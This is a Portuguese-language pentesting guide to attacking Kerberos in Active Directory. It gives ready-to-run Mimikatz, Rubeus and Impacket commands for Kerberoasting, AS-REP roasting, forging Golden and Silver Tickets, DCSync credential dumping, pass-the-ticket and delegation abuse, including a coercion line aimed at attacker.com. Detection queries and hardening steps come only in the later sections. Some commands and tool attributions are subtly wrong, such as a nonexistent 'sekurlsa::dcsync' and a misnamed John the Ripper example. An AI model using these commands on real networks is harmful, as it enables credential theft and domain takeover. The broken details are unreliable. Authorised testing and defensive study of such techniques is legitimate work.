# Guia Completo de Exploração do Kerberos para Pentesters

## Índice
1. [Fundamentos do Kerberos](#1-fundamentos-do-kerberos)
2. [Fluxo de Autenticação Kerberos](#2-fluxo-de-autenticação-kerberos)
3. [Técnicas de Reconhecimento](#3-técnicas-de-reconhecimento)
4. [Kerberoasting](#4-kerberoasting)
5. [AS-REP Roasting](#5-as-rep-roasting)
6. [Golden Ticket Attack](#6-golden-ticket-attack)
7. [Silver Ticket Attack](#7-silver-ticket-attack)
8. [Pass-the-Ticket e Overpass-the-Hash](#8-pass-the-ticket-e-overpass-the-hash)
9. [Abuso de Delegação](#9-abuso-de-delegação)
10. [Ferramentas de Exploração](#10-ferramientas-de-exploração)
11. [Comandos Essenciais](#11-comandos-essenciais)
12. [Detecção e Monitoring](#12-detecção-e-monitoring)
13. [Hardening e Mitigação](#13-hardening-e-mitigação)
14. [Referências e Links Úteis](#14-referências-e-links-úteis)

---

## 1. Fundamentos do Kerberos

### O que é Kerberos?
Kerberos é um protocolo de autenticação de rede desenvolvido pelo MIT em 1983, usado como método de autenticação padrão no Microsoft Active Directory desde o Windows 2000. Ele usa **criptografia de chave simétrica** e **tickets** para autenticação mútua entre cliente e servidor.

### Componentes Principais

| Componente | Descrição |
|------------|-----------|
| **KDC** (Key Distribution Center) | Servidor central que gerencia toda a autenticação. No AD, é executado nos Domain Controllers |
| **AS** (Authentication Service) | Componente do KDC que emite TGTs para usuários |
| **TGS** (Ticket Granting Service) | Componente do KDC que emite tickets de serviço (TGS) |
| **TGT** (Ticket Granting Ticket) | Ticket mestre que prova a identidade do usuário ao KDC |
| **TGS** (Ticket Granting Service) | Ticket específico para acessar um serviço |
| **SPN** (Service Principal Name) | Identificador único para cada serviço no domínio |
| **KRBTGT** | Conta especial do KDC usada para criptografar TGTs |

### Características de Segurança
- **Autenticação Mútua**: Cliente e servidor verificam a identidade um do outro
- **Senhas nunca trafegam na rede**: Apenas hashes e tickets criptografados
- **Tickets com tempo limitado**: Reduzem o impacto de roubo de tickets
- **Replay Protection**: Timestamps impedem reuso de mensagens antigas

---

## 2. Fluxo de Autenticação Kerberos

```
┌─────────┐                           ┌─────────────┐                           ┌─────────┐
│  Client │                           │      KDC     │                           │ Service │
│         │                           │  (Domain     │                           │         │
│         │                           │  Controller) │                           │         │
└────┬────┘                           └──────┬──────┘                           └────┬────┘
     │                                       │                                       │
     │  1. AS-REQ (Nome do usuário)          │                                       │
     │──────────────────────────────────────>│                                       │
     │                                       │                                       │
     │  2. AS-REP (TGT criptografado)        │                                       │
     │<──────────────────────────────────────│                                       │
     │                                       │                                       │
     │  3. TGS-REQ (TGT + SPN do serviço)    │                                       │
     │──────────────────────────────────────>│                                       │
     │                                       │                                       │
     │  4. TGS-REP (Ticket de serviço)       │                                       │
     │<──────────────────────────────────────│                                       │
     │                                       │                                       │
     │  5. AP-REQ (Ticket de serviço)        │                                       │
     │───────────────────────────────────────────────────────────────────────────────>
     │                                       │                                       │
     │  6. AP-REP (Confirmação de acesso)    │                                       │
     │<───────────────────────────────────────────────────────────────────────────────
     │                                       │                                       │
```

### Passo a Passo Detalhado

1. **AS-REQ (Authentication Service Request)**
   - Cliente envia requisição para o AS com seu nome (UPN)
   - Não envia senha ou hash diretamente

2. **AS-REP (Authentication Service Response)**
   - AS verifica credenciais e retorna TGT criptografado com a chave do KRBTGT
   - Também retorna chave de sessão Cliente-TGS

3. **TGS-REQ (Ticket Granting Service Request)**
   - Cliente apresenta TGT + Authenticator (timestamp criptografado com chave de sessão)
   - Solicita ticket para serviço específico (SPN)

4. **TGS-REP (Ticket Granting Service Response)**
   - TGS valida TGT e retorna ticket de serviço criptografado com a chave do serviço
   - Inclui nova chave de sessão Cliente-Serviço

5. **AP-REQ (Application Request)**
   - Cliente apresenta ticket de serviço + novo authenticator ao serviço

6. **AP-REP (Application Response)**
   - Serviço confirma identidade e acesso é concedido

---

## 3. Técnicas de Reconhecimento

### 3.1 Enumeração de SPNs (Service Principal Names)

**Usando setspn.exe (nativo Windows):**
```cmd
setspn -Q */*
setspn -T dominio -Q */*
```

**Usando PowerShell:**
```powershell
# Buscar todas as contas com SPN
$search = New-Object DirectoryServices.DirectorySearcher([ADSI]"")
$search.filter = "(servicePrincipalName=*)"
$results = $search.Findall()

foreach($result in $results) {
    $userEntry = $result.GetDirectoryEntry()
    Write-Host "Object: $($userEntry.name)"
    foreach($SPN in $userEntry.servicePrincipalName) {
        Write-Host "  SPN: $SPN"
    }
}
```

**Contas tipicamente visadas:**
- SQL Server: `MSSQL/servidor.dominio.com`
- IIS/Web: `HTTP/servidor.dominio.com`
- CIFS: `CIFS/servidor.dominio.com`
- LDAP: `LDAP/servidor.dominio.com`

### 3.2 Identificar Delegação

**Computadores com Unconstrained Delegation:**
```powershell
Get-ADComputer -Filter {TrustedForDelegation -eq $true}
```

**Usuários com Constrained Delegation:**
```powershell
Get-ADUser -Filter {TrustedToAuthForDelegation -eq $true}
```

### 3.3 Identificar contas sem Pre-Authentication

```powershell
# PowerView
Get-DomainUser -PreauthNotRequired

# PowerShell nativo
Get-ADUser -Filter {DoesNotRequirePreAuth -eq $true}
```

---

## 4. Kerberoasting

### O que é?
Kerberoasting é uma técnica que explora o fato de que **qualquer usuário autenticado pode solicitar tickets TGS para qualquer SPN**. O ticket é criptografado com o hash da senha da conta de serviço.

### Fluxo do Ataque
```
1. Atacante obtém credencial de usuário domínio (qualquer usuário)
2. Enumera contas com SPNs configurados
3. Solicita TGS para contas de serviço específicas
4. Extrai tickets da memória
5. Realiza cracking offline dos hashes
6. Se bem-sucedido, obtém credenciais da conta de serviço
```

### Por que funciona?
- Qualquer usuário pode solicitar tickets TGS
- Tickets são criptografados com o hash da senha da conta de serviço
- O cracking ocorre offline, sem alertas no DC
- Senhas de contas de serviço frequentemente são fracas

### Execução com PowerView/Invoke-Kerberoast:
```powershell
# Carregar módulo
. .\Invoke-Kerberoast.ps1

# Obter hashes para cracking
Invoke-Kerberoast -OutputFormat Hashcat | Export-Csv hashes.csv -NoTypeInformation
```

### Execução com Rubeus:
```cmd
Rubeus.exe kerberoast /outfile:hashes.txt
```

### Execução com Impacket (Linux):
```bash
python GetUserSPNs.py -request -dc-ip 192.168.1.10 DOMINIO/usuario:senha -outfile hashes.txt
```

### Cracking com Hashcat:
```bash
hashcat -m 13100 hashes.txt wordlist.txt
```

### Cracking com John the Ripper:
```bash
tgsrepcrack.py wordlist.txt ticket.kirbi
```

---

## 5. AS-REP Roasting

### O que é?
Similar ao Kerberoasting, mas foca em contas com **Kerberos Pre-Authentication desabilitado**. Quando pre-auth está desabilitado, o KDC retorna diretamente o AS-REP criptografado com o hash do usuário.

### Pré-requisitos
- Conta com "Do not require Kerberos pre-authentication" habilitado
- Mais raro que contas com SPNs

### Execução:
```bash
# Usando GetNPUsers.py (Impacket)
python GetNPUsers.py -request -dc-ip 192.168.1.10 DOMINIO/usuario

# Usando Rubeus
Rubeus.exe asreproast /outfile:hashes.txt
```

### Execução com PowerView:
```powershell
# Buscar contas vulneráveis
Get-DomainUser -PreauthNotRequired

# Obter hash
Get-DomainUser -PreauthNotRequired | ForEach-Object {
    $_.GetDirectoryEntry().Get("userPrincipalName")
}
```

### Cracking:
```bash
hashcat -m 18200 hashes.txt wordlist.txt
```

### Mitigação
- **NUNCA** desabilite pre-authentication exceto para necessidades legadas específicas
- Use AES encryption
- Monitore evento 4768 com Pre-Auth Type 0

---

## 6. Golden Ticket Attack

### O que é?
Um Golden Ticket é um **TGT forjado** criado usando o hash da conta KRBTGT. Permite ao atacante **impersonar qualquer usuário** no domínio, incluindo Domain Admins.

### O que é necessário:
1. **Hash NTLM da conta KRBTGT**
2. **Nome do domínio**
3. **SID do domínio**
4. **Nome de usuário a impersonar** (geralmente Administrator)
5. **KRBTGT SID** (grupo de administradores)

### Como obter o hash KRBTGT:
```cmd
# Usando Mimikatz (requer acesso admin ao DC)
mimikatz # lsadump::dcsync /user:dominio\krbtgt

# Usando Mimikatz no LSASS
mimikatz # sekurlsa::krbtgt

# Usando Impacket
python secretsdump.py -just-dc-user krbtgt DOMINIO/usuario@DC.dominio.com
```

### Criando Golden Ticket com Mimikatz:
```cmd
mimikatz # kerberos::golden /user:Administrator /domain:dominio.local /sid:S-1-5-21-xxxx-xxxx-xxxx /krbtgt:hash_ntlm_krbtgt /id:500 /groups:512,513,518,519,520 /startoffset:0 /endin:600 /renewmax:10080 /ptt

# Exemplo prático:
kerberos::golden /user:Administrator /domain:corp.local /sid:S-1-5-21-3676245630-1584519168-1098963459 /krbtgt:aad3b435b51404eeaad3b435b51404ee:38fb5559b8b79e3657cbf45f7165a0c5 /id:500 /groups:500,501,513,512,520,518,519 /startoffset:0 /endin:600 /renewmax:10080 /ptt
```

### Criando Golden Ticket com Rubeus:
```cmd
Rubeus.exe golden /user:Administrator /domain:dominio.local /sid:S-1-5-21-xxx /aes256:xxx /ptt
```

### Criando Golden Ticket com ticketer.py (Impacket):
```bash
ticketer.py -nthash hash_krbtgt -domain-sid S-1-5-21-xxx -domain dominio.local Administrator
export KRB5CCNAME=Administrator.ccache
```

### Usando o Golden Ticket:
```cmd
# Após injetar com /ptt
misc::cmd
# Agora você tem um cmd shell como Domain Admin
dir \\dc1\c$
```

### Características do Golden Ticket:
- Acesso completo ao domínio
- Pode durar até 10 anos (configurável)
- Funciona mesmo após mudança de senha de usuários
- **KRBTGT password reset duas vezes** é a única forma de invalidar

### Detecção:
- Tickets com lifetimes muito longos
- Tickets de usuários que nunca logaram
- Evento 4769 com ServiceName krbtgt
- Aumento anormal de TGS requests

---

## 7. Silver Ticket Attack

### O que é?
Um Silver Ticket é um **TGS forjado** criado usando o hash de uma **conta de serviço ou computador**. Mais limitado que Golden Ticket, mas mais difícil de detectar.

### O que é necessário:
1. **Hash NTLM da conta de serviço/computador**
2. **Nome do domínio**
3. **SID do domínio**
4. **SPN do alvo**
5. **Nome de usuário a impersonar**

### Criando Silver Ticket com Mimikatz:
```cmd
# Para acesso CIFS a um servidor
mimikatz # kerberos::golden /user:Administrator /domain:dominio.local /sid:S-1-5-21-xxx /target:servidor.dominio.local /service:cifs /rc4:hash_ntlm_computador /ptt

# Para WMI
kerberos::golden /user:Administrator /domain:dominio.local /sid:S-1-5-21-xxx /target:servidor.dominio.local /service:host /service:rpcss /ptt

# Para LDAP (DCSync)
kerberos::golden /user:Administrator /domain:dominio.local /sid:S-1-5-21-xxx /target:dc.dominio.local /service:ldap /rc4:hash_ntlm_dc /ptt
```

### Criando Silver Ticket com ticketer.py:
```bash
ticketer.py -nthash hash_servico -domain-sid S-1-5-21-xxx -domain dominio.local -spn cifs/servidor.dominio.local Administrator
export KRB5CCNAME=Administrator.ccache
```

### Comum SPNs para Silver Tickets:

| Serviço | SPN | Uso |
|---------|-----|-----|
| CIFS | cifs/servidor | Acesso a arquivos |
| HOST | host/servidor | WMI, PowerShell Remoting |
| RPCSS | rpcss/servidor | RPC, DCOM |
| LDAP | ldap/servidor | DCSync |
| HTTP | http/servidor | Web apps |
| MSSQL | mssql/servidor | SQL Server |

### Silver Ticket para DCSync:
```cmd
mimikatz # kerberos::golden /user:Administrator /domain:dominio.local /sid:S-1-5-21-xxx /target:dc.dominio.local /service:ldap /rc4:hash_dc_ntlm /ptt
mimikatz # lsadump::dcsync /user:dominio\Administrator
```

### Características do Silver Ticket:
- Escopo limitado ao serviço específico
- Mais difícil de detectar (sem comunicação com DC)
- Não requer acesso ao DC para uso
- Duração limitada (normalmente 10 horas)

### Detecção:
- Logon events (4624) sem correspondente TGS request (4769)
- Tickets com valores anômalos
- Evento 4627 com discrepâncias de PAC

---

## 8. Pass-the-Ticket e Overpass-the-Hash

### Pass-the-Ticket (PtT)
Ataque onde um ticket válido é roubado e reutilizado para autenticação.

```cmd
# Exportar tickets com Mimikatz
mimikatz # sekurlsa::tickets /export

# Importar ticket
mimikatz # kerberos::ptt ticket.kirbi

# Listar tickets atuais
mimikatz # kerberos::list

# Limpar tickets
mimikatz # kerberos::purge
```

```bash
# Linux - converter e usar
ticketConverter.py ticket.kirbi ticket.ccache
export KRB5CCNAME=ticket.ccache
psexec.py -k -no-pass DOMINIO/usuario@servidor.dominio.com
```

### Overpass-the-Hash (Pass-the-Key)
Usa um hash NTLM para obter um TGT válido, essencialmente "overpassando" o hash.

```cmd
# Mimikatz
mimikatz # sekurlsa::pth /user:Administrator /domain:dominio.local /ntlm:hash_ntlm

# Rubeus
Rubeus.exe asktgt /user:Administrator /domain:dominio.local /rc4:hash_ntlm /ptt
```

### Diferença entre PtH e PtT:
| Aspecto | Pass-the-Hash | Pass-the-Ticket |
|---------|---------------|-----------------|
| Protocolo | NTLM | Kerberos |
| Requer | Hash NTLM | Ticket válido (TGT/TGS) |
| MFA | Não protege | Não protege |
| Escopo | Geralmente local | Depends no ticket |

---

## 9. Abuso de Delegação

### 9.1 Unconstrained Delegation
Quando um serviço tem Unconstrained Delegation, ele **recebe e armazena o TGT do usuário** que se autentica nele.

**Exploração:**
1. Comprometer servidor com Unconstrained Delegation
2. Forçar autenticação de usuário privilegiado (Domain Admin)
3. Capturar TGT da memória
4. Usar o TGT para acesso

```cmd
# Encontrar computadores com Unconstrained Delegation
Get-ADComputer -Filter {TrustedForDelegation -eq $true}

# Dump de tickets (Mimikatz)
mimikatz # sekurlsa::tickets /export
```

**Forçar autenticação (coerção):**
```powershell
# PetitPotam
 PetitPotam.exe attacker.com servidor_vulneravel

# Printer Bug
Invoke-WebRequest -Uri "http://servidor_vulneravel/print" -Method POST
```

### 9.2 Constrained Delegation
O serviço pode impersonar usuários **apenas para serviços específicos** listados.

**Exploração:**
1. Obter credenciais do serviço com constrained delegation
2. Usar S4U2self para obter ticket como qualquer usuário
3. Usar S4U2proxy para obter ticket para serviços autorizados

```cmd
# Rubeus para S4U
Rubeus.exe s4u /user:servico /rc4:hash_servico /impersonateuser:Administrator /target:servico_alvo /service:cifs
```

### 9.3 Resource-Based Constrained Delegation (RBCD)
A delegação é configurada **no serviço de destino**, especificando quais contas podem se delegar a ele.

**Exploração:**
```powershell
# Adicionar conta ao msDS-AllowedToActOnBehalfOfOtherIdentity
Set-ADComputer alvo -PrincipalsAllowedToDelegateToAccount @("conta_atacante$")

# Rubeus
Rubeus.exe s4u /user:conta_atacante$ /rc4:hash_computador /altservice:cifs /target:alvo.dominio.local /ptt
```

---

## 10. Ferramentas de Exploração

### 10.1 Mimikatz
**O canivete suíço da exploração Kerberos**

```cmd
# Comandos essenciais
privilege::debug
sekurlsa::tickets /export
kerberos::list /export
kerberos::ptt ticket.kirbi
kerberos::golden /user:Administrator /domain:... /sid:... /krbtgt:... /ptt
lsadump::dcsync /user:dominio\krbtgt
lsadump::dcsync /user:dominio\Administrator
```

### 10.2 Rubeus
**Ferramenta C# focada em Kerberos**

```cmd
# Kerberoasting
Rubeus.exe kerberoast /outfile:hashes.txt

# AS-REP Roasting
Rubeus.exe asreproast /outfile:hashes.txt

# Dump tickets
Rubeus.exe dump /service:krbtgt

# Pass-the-Ticket
Rubeus.exe ptt /ticket:ticket.kirbi

# AskTGT
Rubeus.exe asktgt /user:Administrator /ntlm:hash /ptt

# S4U (delegação)
Rubeus.exe s4u /user:servico /rc4:hash /impersonateuser:Administrator

# Converter kirbi para ccache
Rubeus.exe kirbi2ccache /ticket:ticket.kirbi
```

### 10.3 Impacket (Python)
**Coleção de scripts para Linux**

```bash
# Get TGT
getTGT.py DOMINIO/usuario:senha
getTGT.py -hashes :hash_ntlm DOMINIO/usuario

# Get ST (Service Ticket)
getST.py -spn servidor DOMINIO/usuario:senha
getST.py -hashes :hash_ntlm -spn servidor DOMINIO/usuario

# Kerberoasting
GetUserSPNs.py -request DOMINIO/usuario:senha
GetUserSPNs.py -request -hashes :hash_ntlm DOMINIO/usuario

# AS-REP Roasting
GetNPUsers.py DOMINIO/usuario:senha
GetNPUsers.py -usersfile usuarios.txt DOMINIO/

# DCSync
secretsdump.py DOMINIO/usuario:senha@dc.dominio.com
secretsdump.py -just-dc-user krbtgt DOMINIO/usuario:senha@dc.dominio.com

# Ticket converter
ticketConverter.py ticket.kirbi ticket.ccache

# Ticketer (Golden/Silver)
ticketer.py -nthash krbtgt_hash -domain-sid SID -domain DOMINIO Administrator
ticketer.py -nthash servico_hash -domain-sid SID -domain DOMINIO -spn cifs/servidor Administrator

# Exec com ticket
wmiexec.py -k -no-pass usuario@servidor
psexec.py -k -no-pass usuario@servidor
smbexec.py -k -no-pass usuario@servidor
```

### 10.4 PowerSploit / PowerView
**Módulos PowerShell para enumeração**

```powershell
# Enumeração de domínio
Get-DomainUser
Get-DomainComputer
Get-DomainGroup

# Kerberoasting
Invoke-Kerberoast -OutputFormat Hashcat

# Enumeração de SPNs
Get-DomainUser | Where-Object {$_.ServicePrincipalName -ne ""}

# Delegação
Get-ADComputer -Filter {TrustedForDelegation -eq $true}
Get-ADUser -Filter {TrustedToAuthForDelegation -eq $true}

# Controles de segurança
Get-DomainPolicyData | ConvertFrom-Json
```

### 10.5 BloodHound
**Análise de caminhos de ataque no AD**

```bash
# Coletor (SharpHound)
.\SharpHound.exe -c All

# Queries úteis
# Encontrar kerberoastable users
MATCH (u:User)-[:HasSession]->()-[:AdminTo]->(c:Computer) 
WHERE u.serviceprincipalname IS NOT NULL 
RETURN u.name, u.serviceprincipalname

# Encontrar constrained delegation
MATCH (u:User)-[:AllowedToDelegate]->(c:Computer) 
RETURN u.name, c.name
```

---

## 11. Comandos Essenciais

### Enumeração Inicial
```cmd
# Verificar domain info
nltest /dclist:dominio
net user /domain
net group "Domain Admins" /domain

# SPN enumeration
setspn -Q */*
setspn -T dominio -Q */*

# Query LDAP
ldapsearch -x -H ldap://dc.dominio.com -D "usuario@dominio.com" -W -b "DC=dominio,DC=com" "(servicePrincipalName=*)"
```

### Kerberoasting Completo
```cmd
# Passo 1: Solicitar tickets
setspn.exe -T dominio -Q */* | findstr CN=Users

# Passo 2: Extrair com Rubeus
Rubeus.exe kerberoast /outfile:hashes.txt

# Passo 3: Cracking
hashcat -m 13100 hashes.txt wordlist.txt
```

### Golden Ticket Completo
```cmd
# Obter krbtgt hash
mimikatz # lsadump::dcsync /user:dominio\krbtgt

# Obter domain SID
wmic.exe /node:localhost path win32_useraccount where name="administrator" get sid

# Criar e usar ticket
mimikatz # kerberos::golden /user:Administrator /domain:dominio.local /sid:S-1-5-21-xxx /krbtgt:hash /id:500 /groups:512 /ptt
mimikatz # misc::cmd
```

### DCSync
```cmd
# dump completo
mimikatz # lsadump::dcsync /domain:dominio.local /all

# usuário específico
mimikatz # lsadump::dcsync /user:dominio\Administrator

# Via sekurlsa
mimikatz # sekurlsa::dcsync /domain:dominio.local /user:krbtgt
```

---

## 12. Detecção e Monitoring

### 12.1 Event IDs Importantes

| Event ID | Nome | Descrição |
|----------|------|-----------|
| 4768 | TGT Requested | Requisição de TGT (sucesso) |
| 4769 | TGS Requested | Requisição de TGS (sucesso) |
| 4770 | TGS Renewed | Renovação de TGS |
| 4771 | Pre-Auth Failed | Falha de pre-authentication |
| 4624 | Logon Successful | Logon bem-sucedido |
| 4627 | Logon Info (Group Membership) | Info de grupo no logon |
| 4672 | Admin Logon | Logon com privilégios administrativos |

### 12.2 Queries SIEM

**Detectar Kerberoasting (Splunk):**
```spl
Event.EventData.TicketEncryptionType="0x17" 
Event.System.EventID="4769" 
Event.EventData.ServiceName!="*" 
Event.EventData.ServiceName!="krbtgt"
| stats count by Event.EventData.TargetUserName, Event.EventData.ServiceName, Event.EventData.IpAddress
```

**Detectar AS-REP Roasting:**
```spl
Event.System.EventID="4768" 
Event.EventData.PreAuthType="0"
| stats count by Event.EventData.AccountName
```

**Detectar Golden Ticket (tickets longos):**
```spl
Event.System.EventID="4769" 
Event.EventData.TicketLifetime > 600
| stats count by Event.EventData.AccountName, Event.EventData.ServiceName
```

**Detectar Overpass-the-Hash:**
```spl
Event.System.EventID="4768" 
Event.EventData.TicketEncryptionType="0x17" 
Event.EventData.AccountName!="$"
| stats count by Event.EventData.AccountName
```

### 12.3 Indicadores de Comprometimento (IoCs)

**Kerberoasting:**
- Múltiplos eventos 4769 de um único usuário
- TicketEncryptionType 0x17 (RC4)
- Service Names que não são contas de máquina

**Golden Ticket:**
- Tickets com lifetime muito longo (>10 horas)
- Tickets de usuários que nunca logaram
- RID 500 (Administrator) de IPs suspeitos

**Silver Ticket:**
- Logon (4624) sem TGS request (4769) correspondente
- Ticket encryption types inconsistentes

**Delegation Abuse:**
- Computadores com TrustedForDelegation
- Mudanças em msDS-AllowedToActOnBehalfOfOtherIdentity

---

## 13. Hardening e Mitigação

### 13.1 Proteção KRBTGT

```powershell
# Rotação de senha (FAZER DUAS VEZES para invalidar tickets existentes)
Set-ADAccountPassword -Identity krbtgt -Reset
Set-ADAccountPassword -Identity krbtgt -Reset

# Schedule: A cada 180 dias ou após incidentes
```

### 13.2 Senhas Fortes para Contas de Serviço

```powershell
# Política de senhas robusta para SPN accounts
# Mínimo 25+ caracteres
# Usar gMSA (Group Managed Service Accounts)
```

### 13.3 Configurações de Kerberos

```powershell
# Forçar AES encryption
Set-ADUser -Identity usuario -KerberosEncryptionType AES128,AES256

# Disable RC4
# Via GPO: Computer Configuration > Windows Settings > Security Settings > Local Policies > Security Options > Network security: Configure encryption types allowed for Kerberos
```

### 13.4 Gerenciamento de Delegação

```powershell
# Disable unconstrained delegation
Set-ADComputer -Identity servidor -TrustedForDelegation $false

# Usar constrained delegation apenas quando necessário
Set-ADUser -Identity servico -TrustedToAuthForDelegation $true
-Add @{ "msDS-AllowedToDelegateTo" = @("cifs/servico.dominio.com") }

# Colocar contas sensíveis no Protected Users
Add-ADGroupMember -Identity "Protected Users" -Members Administrador
```

### 13.5 Auditoria

```powershell
# Habilitar auditoria avançada
auditpol.exe /set /category:"Account Logon" /success:enable /failure:enable
auditpol.exe /set /category:"Logon/Logoff" /success:enable /failure:enable
```

### 13.6 Least Privilege

```powershell
# Limitar Domain Admins
# Criar contas de admin separadas
# Usar tiered admin model (Tier 0, Tier 1, Tier 2)

# Remover permissões DCSync desnecessárias
Get-ADUser -Filter {(
  -not (MemberOf -Recursive -eq (Get-ADGroup "Domain Admins"))
)}
```

### 13.7 Checklist de Proteção

| Configuração | Status |
|--------------|--------|
| KRBTGT password rotation (180 dias) | ☐ |
| Senhas serviço ≥ 25 caracteres | ☐ |
| AES encryption habilitado | ☐ |
| RC4 desabilitado | ☐ |
| Unconstrained delegation disabled | ☐ |
| Protected Users group configurado | ☐ |
| MFA para admins | ☐ |
| LDAP signing enforced | ☐ |
| Monitoramento 4768/4769 configurado | ☐ |
| Alertas para volume anormal | ☐ |

---

## 14. Referências e Links Úteis

### Documentação Oficial
- [MITRE ATT&CK - Kerberos Attacks](https://attack.mitre.org/techniques/T1558/)
- [Microsoft - Kerberos Hardening](https://learn.microsoft.com/en-us/windows-server/security/kerberos/kerberos-authentication-overview)
- [Microsoft - Best Practices for Securing AD](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/plan/security-best-practices/best-practices-for-securing-active-directory)

### Ferramentas
- [Mimikatz](https://github.com/gentilkiwi/mimikatz)
- [Rubeus](https://github.com/GhostPack/Rubeus)
- [Impacket](https://github.com/SecureAuthCorp/impacket)
- [PowerSploit](https://github.com/PowerShellMafia/PowerSploit)
- [BloodHound](https://github.com/BloodHoundAD/BloodHound)

### Artigos Técnicos
- [Harmj0y - Kerberoasting](https://www.harmj0y.net/blog/powershell/kerberoasting-without-mimikatz/)
- [ADSecurity - Detecting Kerberoasting](https://adsecurity.org/?p=3458)
- [TrustedSec - The Art of Detecting Kerberoast](https://trustedsec.com/blog/art_of_kerberoast)

### MITRE ATT&CK References
- T1558.001 - Golden Ticket
- T1558.002 - Silver Ticket  
- T1558.003 - Kerberoasting
- T1558.004 - AS-REP Roasting
- T1550.003 - Pass the Ticket

---

## Quick Reference Card

### Ataque → Ferramenta → Comando
| Ataque | Ferramenta | Comando |
|--------|------------|---------|
| Kerberoasting | Rubeus | `Rubeus.exe kerberoast /outfile:hashes.txt` |
| Kerberoasting | Impacket | `python GetUserSPNs.py -request DOMINIO/usuario:senha` |
| AS-REP Roasting | Rubeus | `Rubeus.exe asreproast /outfile:hashes.txt` |
| Golden Ticket | Mimikatz | `kerberos::golden /user:Admin /domain:... /sid:... /krbtgt:... /ptt` |
| Silver Ticket | Mimikatz | `kerberos::golden /user:Admin /domain:... /sid:... /service:cifs /target:srv /rc4:... /ptt` |
| DCSync | Mimikatz | `lsadump::dcsync /user:dominio\krbtgt` |
| Pass-the-Ticket | Mimikatz | `kerberos::ptt ticket.kirbi` |
| Overpass-the-Hash | Mimikatz | `sekurlsa::pth /user:Admin /ntlm:hash` |

### Hash Types para Cracking
| Attack | Hashcat Mode | JtR Format |
|--------|--------------|------------|
| Kerberos TGS | 13100 | krb5tgs |
| AS-REP | 18200 | krb5asrep |
| NTLM | 1000 | nt |
| RC4 (Net-NTLM) | 5600 | netntlm |

---

**Nota**: Este guia é para fins educacionais e de pentesting autorizado. Sempre obtenha permissão por escrito antes de realizar testes de segurança em qualquer sistema.
